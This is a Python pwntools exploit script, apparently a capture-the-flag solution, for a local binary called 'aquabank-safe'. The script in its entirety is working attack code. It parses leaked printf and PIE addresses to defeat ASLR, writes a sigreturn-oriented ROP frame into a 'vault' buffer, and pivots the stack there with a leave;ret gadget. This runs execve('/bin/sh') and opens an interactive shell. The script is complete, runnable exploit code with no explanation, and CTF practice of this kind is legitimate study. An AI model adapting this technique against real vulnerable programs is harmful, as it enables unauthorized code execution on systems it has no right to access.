#!/usr/bin/env python3 
from pwn import * 

context.binary =elf=ELF("./aquabank-safe",checksec=False)
libc = ELF("./libc.so.6", checksec=False)
p=process(elf.path)

p.recvuntil(b"> ")
p.sendline(b"1")
p.recvuntil(b"[diag] printf @ ")
leak_printf = int(p.recvline().strip(),16)
p.recvuntil(b"[diag] entry  @ ")
leak_PIE = int(p.recvline().strip(),16)


libc.address = leak_printf - libc.sym["printf"]
elf.address = leak_PIE - elf.sym["diagnostics"]

log.info(f"printf leak = {leak_printf:#x}")
log.info(f"leak pie = {leak_PIE:#x}")
log.info(f"libc base  = {libc.address:#x}")
log.info(f"PIE base = {elf.address:#x}")
binish = next(libc.search(b"/bin/sh\x00"))

vault = elf.sym.vault

rop_libc = ROP(libc)
rax = rop_libc.find_gadget(["pop rax","ret"])[0]
sys_call = rop_libc.find_gadget(["syscall","ret"])[0]

rop = ROP(elf)
leave_ret = rop.find_gadget(["leave", "ret"])[0] 
log.info(f"leave_Ret address = {leave_ret:#x}")


frame = SigreturnFrame()

frame.rax = 59
frame.rdi = binish
frame.rdx = 0
frame.rsi = 0 
frame.rip= sys_call
frame.rsp = vault + 0x800

vault_payload = flat(
    0,
    rax,
    15,
    sys_call,
    bytes(frame)
)

p.recvuntil(b"> ")
p.sendline(b"2")
p.recvuntil(b"bytes): ")
p.sendline(str(len(vault_payload)).encode())
p.recvuntil(b"bytes:\n")
p.send(vault_payload)


payload = flat(
    b"A" * 8,
    vault,
    leave_ret
)
print(f"payload length: {len(payload)}")


p.recvuntil(b"> ")
p.sendline(b"3")

p.recvuntil(b"combination:\n")
p.send(payload)

p.interactive()